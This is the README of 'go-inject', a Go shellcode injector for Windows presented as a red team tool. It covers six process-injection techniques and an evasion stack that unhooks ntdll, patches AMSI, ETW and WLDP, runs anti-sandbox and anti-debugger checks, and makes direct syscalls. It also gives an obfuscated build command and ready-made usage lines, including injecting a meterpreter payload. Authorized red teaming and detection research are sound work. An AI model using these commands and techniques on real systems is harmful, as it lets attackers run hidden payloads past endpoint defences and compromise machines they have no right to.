# go-inject

Remote process shellcode injector for authorized red team use. Injects raw shellcode into a target process using six injection techniques, with a full evasion stack applied before injection.

> **For authorized use only.** Only run against systems you own or have explicit written permission to test.

## Build

Cross-compile from Linux (requires Go 1.22+):

```sh
GOOS=windows GOARCH=amd64 CGO_ENABLED=0 \
  garble -seed=random -literals build -ldflags="-s -w -H windowsgui" \
  -o go-inject.exe ./cmd/go-inject/
```

## Usage

```
go-inject.exe -pid <pid> -f <shellcode.bin> [flags]
cat shellcode.bin | go-inject.exe -pid <pid> [flags]
```

## Injection Techniques

| Flag | Technique | Notes |
|------|-----------|-------|
| `crt` | Classic Remote Thread | Default. `NtAllocateVirtualMemory` → write → `NtProtectVirtualMemory` (RX) → `NtCreateThreadEx`. |
| `hijack` | Thread Hijack | Suspend a thread, capture its `CONTEXT`, overwrite `RIP` to shellcode address, resume. |
| `apc` | APC Injection | Queue a user-mode APC to every thread in the target. Fires when a thread enters an alertable wait. |
| `earlybird` | Early Bird APC | Spawn a sacrificial process suspended, inject before its entry point, resume. EDR hooks not yet loaded. |
| `stomp` | Module Stomp | Overwrite a loaded DLL's `.text` section in the target process. Shellcode runs from an existing code region. |
| `section` | Shared Section | `NtCreateSection` + `NtMapViewOfSection` in both processes. Shellcode is written locally and appears in the target without `NtWriteVirtualMemory`. |

All techniques allocate memory as `RW`, write shellcode, then flip to `RX` — never `RWX`.

## Evasion Stack

Applied before injection (all on by default):

- **ntdll unhook** — Maps a clean copy of `ntdll.dll` from `\KnownDlls` and byte-copies its `.text` section over the in-memory copy, removing EDR userland detour hooks.
- **Sandbox/debugger checks** — Timing check (500 ms sleep), `IsDebuggerPresent`, `ProcessDebugPort`, `PEB.NtGlobalFlag`, and process count threshold.
- **AMSI/ETW/WLDP patching** — Patches `AmsiScanBuffer`, `EtwEventWrite`, and `WldpQueryDynamicCodeTrust` in-process to neutralise runtime scanning.

All NT calls use direct syscalls (Hell's Gate / Halo's Gate SSN resolution) to bypass hooked `ntdll` stubs.

## Flags

```
-pid <n>          Target process ID (required for all techniques except earlybird)
-f <path>         Shellcode file (raw binary). Omit to read from stdin.
-t <name>         Injection technique (default: crt)
-sacrifice <path> Sacrificial process for earlybird (default: C:\Windows\System32\svchost.exe)
-no-unhook        Disable ntdll unhooking
-no-patch         Disable AMSI/ETW/WLDP patches
-no-check         Disable sandbox/debugger checks
-h                Show usage
```

## Examples

```sh
# Classic remote thread into a target process
go-inject.exe -pid 1234 -f meterpreter.bin

# Thread hijack
go-inject.exe -pid 1234 -f shell.bin -t hijack

# APC injection (target must have an alertable thread)
go-inject.exe -pid 1234 -f shell.bin -t apc

# Early Bird — spawn svchost.exe and inject before entry point
go-inject.exe -f shell.bin -t earlybird

# Early Bird with custom sacrificial process
go-inject.exe -f shell.bin -t earlybird -sacrifice C:\Windows\System32\RuntimeBroker.exe

# Shared section (avoids NtWriteVirtualMemory)
go-inject.exe -pid 1234 -f shell.bin -t section

# Module stomp (shellcode runs from existing DLL code region)
go-inject.exe -pid 1234 -f shell.bin -t stomp

# Pipe shellcode from stdin
cat shell.bin | go-inject.exe -pid 1234 -t crt
```

## Project Layout

```
go-inject/
├── cmd/go-inject/
│   └── main.go               Entry point, flag parsing, evasion stack orchestration
└── internal/
    ├── evasion/
    │   ├── patch.go          AMSI / ETW / WLDP in-process patching
    │   ├── antidbg.go        Sandbox and debugger detection
    │   └── unhook.go         ntdll .text restore from \KnownDlls
    ├── injector/
    │   ├── injector.go       Shared helpers: openTarget, allocWriteProtect, closeHandle
    │   ├── crt.go            Classic Remote Thread technique
    │   ├── hijack.go         Thread Hijack technique
    │   ├── apc.go            APC Injection technique
    │   ├── earlybird.go      Early Bird APC technique
    │   ├── section.go        Shared Section technique
    │   └── stomp.go          Module Stomp technique
    └── winsys/
        ├── hellsgate.go      Hell's Gate / Halo's Gate SSN resolution
        ├── syscall.go        SSN variable table + InitSSNs()
        └── syscall_amd64.s   Direct syscall stub (Plan 9 assembly)
```
